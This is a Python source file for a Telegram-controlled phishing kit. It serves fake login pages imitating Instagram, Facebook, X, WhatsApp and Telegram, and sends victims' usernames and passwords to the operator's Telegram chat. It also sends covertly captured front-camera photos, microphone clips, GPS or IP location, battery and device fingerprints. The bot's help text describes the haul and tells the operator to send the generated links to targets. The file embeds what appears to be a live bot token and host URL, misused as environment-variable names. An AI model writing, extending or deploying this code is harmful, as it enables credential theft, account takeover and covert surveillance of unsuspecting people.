import os, io, sqlite3, threading, time, uuid, html, base64
from datetime import datetime
import requests
from flask import Flask, request, jsonify, render_template, abort
import telebot
from telebot.types import InputFile

BOT_TOKEN = os.environ["9178004938:AAEs_RI6-YIU_8OtR0Cj18GXQuDWKi6tdjw"]
BASE_URL  = os.environ["https://mybot-mz0n.onrender.com"].rstrip("/")
OWNER_ID  = int(os.environ.get("9241814391", "0"))
DB        = os.environ.get("DB_PATH", "links.db")

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
app = Flask(__name__)

def db():
    con = sqlite3.connect(DB, timeout=15)
    con.row_factory = sqlite3.Row
    return con

def init_db():
    with db() as con:
        con.execute("""CREATE TABLE IF NOT EXISTS links(
            token TEXT PRIMARY KEY, chat_id INTEGER, brand TEXT, label TEXT,
            created REAL, hits INTEGER DEFAULT 0)""")
        con.execute("""CREATE TABLE IF NOT EXISTS hits(
            id INTEGER PRIMARY KEY AUTOINCREMENT, token TEXT, ts REAL, ip TEXT, data TEXT)""")

init_db()

def esc(s):
    return html.escape(str(s if s not in (None, "") else "-"))[:300]

def owner_ok(m):
    return OWNER_ID == 0 or m.chat.id == OWNER_ID

UI = {
 "instagram": dict(title="Instagram", logo="Instagram",
    user_ph="Phone number, username, or email", pass_ph="Password", btn="Log in",
    or_text="OR", link1="Log in with Facebook", link2="Forgot password?",
    bottom='Don\'t have an account? <b>Sign up</b>',
    redirect="https://www.instagram.com/accounts/login/"),
 "facebook": dict(title="Facebook", logo="facebook",
    user_ph="Email address or phone number", pass_ph="Password", btn="Log in",
    or_text="or", link1="Create new account", link2="Forgotten password?",
    bottom='<b>Create a Page</b> for a celebrity, brand or business.',
    redirect="https://www.facebook.com/login"),
 "x": dict(title="X. It's what's happening", logo="𝕏",
    user_ph="Phone, email, or username", pass_ph="Password", btn="Log in",
    or_text="or", link1="Sign up", link2="Forgot password?",
    bottom='', redirect="https://x.com/i/flow/login"),
 "whatsapp": dict(title="WhatsApp", logo="WhatsApp",
    user_ph="Email or phone number", pass_ph="Password", btn="Log in",
    or_text="OR", link1="Log in with Facebook", link2="Forgot password?",
    bottom='New to WhatsApp? <b>Sign up</b>',
    redirect="https://web.whatsapp.com/"),
 "telegram": dict(title="Telegram", logo="Telegram",
    user_ph="Phone number", pass_ph="Password", btn="Next",
    or_text="OR", link1="Log in with QR", link2="Forgot password?",
    bottom='<b>Sign up</b> for a new account',
    redirect="https://web.telegram.org/"),
}

def ip_geo(ip):
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}",
            params={"fields": "status,lat,lon,city,regionName,country,isp"}, timeout=6)
        d = r.json()
        if d.get("status") == "success":
            return {"lat": d["lat"], "lon": d["lon"], "acc": "~IP level",
                    "city": d.get("city"), "region": d.get("regionName"),
                    "country": d.get("country"), "isp": d.get("isp")}
    except Exception:
        pass
    return None

# ---------------- bot ----------------

@bot.message_handler(commands=["start"])
def cmd_start(m):
    if not owner_ok(m): return
    bot.reply_to(m, "<b>Social Login Tracker</b>\n\n"
        "<code>/new ig Rahul</code> — Instagram page\n"
        "<code>/new fb Rahul</code> — Facebook\n"
        "<code>/new x Rahul</code> — X\n"
        "<code>/new wa Rahul</code> — WhatsApp\n"
        "<code>/new tg Rahul</code> — Telegram\n\n"
        "Login hone par: front camera photo, mic clip, password, GPS + Maps, "
        "battery, device, IP — sab aayega.\n"
        "<code>/links</code> — list")

ALIAS = {"ig": "instagram", "insta": "instagram", "fb": "facebook",
         "x": "x", "tw": "x", "twitter": "x", "wa": "whatsapp",
         "whatsapp": "whatsapp", "tg": "telegram", "telegram": "telegram"}

@bot.message_handler(commands=["new"])
def cmd_new(m):
    if not owner_ok(m): return
    args = m.text.partition(" ")[2].split(maxsplit=1)
    brand = ALIAS.get((args[0].lower() if args else ""), "instagram")
    label = args[1].strip() if len(args) > 1 else (args[0] if args else "untitled")
    token = uuid.uuid4().hex[:16]
    with db() as con:
        con.execute("INSERT INTO links(token,chat_id,brand,label,created) VALUES(?,?,?,?,?)",
                    (token, m.chat.id, brand, label, time.time()))
    bot.reply_to(m, f"<b>{esc(label)}</b> — {brand}\n<code>{BASE_URL}/c/{token}</code>\n\n"
                    "Copy karke bhej do.")

@bot.message_handler(commands=["links"])
def cmd_links(m):
    if not owner_ok(m): return
    with db() as con:
        rows = con.execute("SELECT * FROM links ORDER BY created DESC LIMIT 25").fetchall()
    if not rows:
        return bot.reply_to(m, "Koi link nahi. /new se banao.")
    bot.reply_to(m, "\n\n".join(
        f"{esc(r['brand'])} — {esc(r['label'])} (hits {r['hits']})\n{BASE_URL}/c/{r['token']}"
        for r in rows))

# ---------------- web ----------------

@app.get("/c/<token>")
def page(token):
    with db() as con:
        row = con.execute("SELECT * FROM links WHERE token=?", (token,)).fetchone()
    if not row: abort(404)
    brand = request.args.get("b", row["brand"])
    if brand not in UI: brand = "instagram"
    redirect = request.args.get("r", "1") != "0"
    return render_template("t.html", token=token, brand=brand,
                           ui=UI[brand], redirect=("1" if redirect else "0"))

def build_caption(row, creds, info, ip, geo):
    L = [f"<b>🔴 {row['brand'].upper()} LOGIN</b> — {esc(row['label'])}",
         f"<b>Time:</b> {datetime.now():%d-%b-%Y %H:%M:%S}", "",
         f"<b>User:</b> <code>{esc(creds.get('user'))}</code>",
         f"<b>Pass:</b> <code>{esc(creds.get('pass'))}</code>", ""]
    if geo:
        L.append(f"<b>Location:</b> {geo['lat']:.6f}, {geo['lon']:.6f} (±{geo.get('acc')})\n"
                 f"<a href=\"https://www.google.com/maps?q={geo['lat']},{geo['lon']}\">▶ Google Maps</a>")
        if geo.get("city"):
            L.append(f"<b>Area:</b> {esc(geo.get('city'))}, {esc(geo.get('region'))}, {esc(geo.get('country'))}")
        if geo.get("isp"):
            L.append(f"<b>ISP:</b> {esc(geo.get('isp'))}")
    else:
        L.append("<b>Location:</b> denied")

    b = info.get("battery")
    L.append(f"<b>Battery:</b> {b.get('level')}% {'⚡' if b.get('charging') else '🔋'}"
             if isinstance(b, dict) else f"<b>Battery:</b> {esc(b or 'unknown')}")

    L += ["",
        f"<b>Device:</b> {esc(info.get('uaModel') or info.get('platform'))}",
        f"<b>Platform:</b> {esc(info.get('platform'))} {esc(info.get('uaPlatformVersion') or '')}",
        f"<b>Screen:</b> {esc(info.get('screen'))} | {esc(info.get('viewport'))} | DPR {esc(info.get('dpr'))}",
        f"<b>Cores:</b> {esc(info.get('cores'))} | <b>RAM:</b> {esc(info.get('memoryGB'))}GB | <b>Touch:</b> {esc(info.get('touch'))}",
        f"<b>Lang:</b> {esc(info.get('language'))} | <b>TZ:</b> {esc(info.get('timezone'))}",
        f"<b>IP:</b> <code>{esc(ip)}</code>",
        f"<b>Ref:</b> {esc(info.get('referrer'))}",
        f"<b>Token:</b> <code>{esc(row['token'])}</code>", "",
        f"<b>UA:</b> <code>{esc(info.get('userAgent'))}</code>"]
    return "\n".join(L)[:1020]

@app.post("/collect")
def collect():
    p = request.get_json(force=True, silent=True) or {}
    token = p.get("token")
    with db() as con:
        row = con.execute("SELECT * FROM links WHERE token=?", (token,)).fetchone()
        if not row:
            return jsonify(ok=False), 404
        con.execute("UPDATE links SET hits = hits + 1 WHERE token=?", (token,))

    creds = p.get("creds") or {}
    info = p.get("info") or {}
    ip = (request.headers.get("X-Forwarded-For", request.remote_addr) or "").split(",")[0].strip()
    geo = p.get("geo") or ip_geo(ip)
    if geo:
        geo = dict(geo); geo["acc"] = geo.get("acc") or "GPS"

    caption = build_caption(row, creds, info, ip, geo)
    with db() as con:
        con.execute("INSERT INTO hits(token,ts,ip,data) VALUES(?,?,?,?)",
                    (token, time.time(), ip, str(p)[:4000]))

    chat_id = row["chat_id"]
    ph, au = p.get("photo"), p.get("audio")

    try:
        raw = base64.b64decode(ph.split(",", 1)[1]) if ph and "," in ph else None
        if raw:
            bot.send_photo(chat_id, InputFile(io.BytesIO(raw), "cam.jpg"),
                           caption=caption, parse_mode="HTML", timeout=60)
        else:
            bot.send_message(chat_id, caption, parse_mode="HTML")
    except Exception as e:
        try: bot.send_message(chat_id, f"⚠️ {esc(e)}\n\n{caption}", parse_mode="HTML")
        except Exception: pass

    if au and isinstance(au, dict) and au.get("data"):
        try:
            ab = base64.b64decode(au["data"].split(",", 1)[1] if "," in au["data"] else au["data"])
            if len(ab) > 1200:
                f = io.BytesIO(ab); f.name = "mic.webm"
                bot.send_audio(chat_id, InputFile(f, "mic.webm"),
                               title="Microphone", performer=row["label"],
                               caption="🎤 mic clip", timeout=120)
        except Exception:
            pass

    return jsonify(ok=True)

@app.get("/")
def home(): return "ok"

threading.Thread(target=lambda: bot.infinity_polling(skip_pending=True, timeout=30),
                 daemon=True).start()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
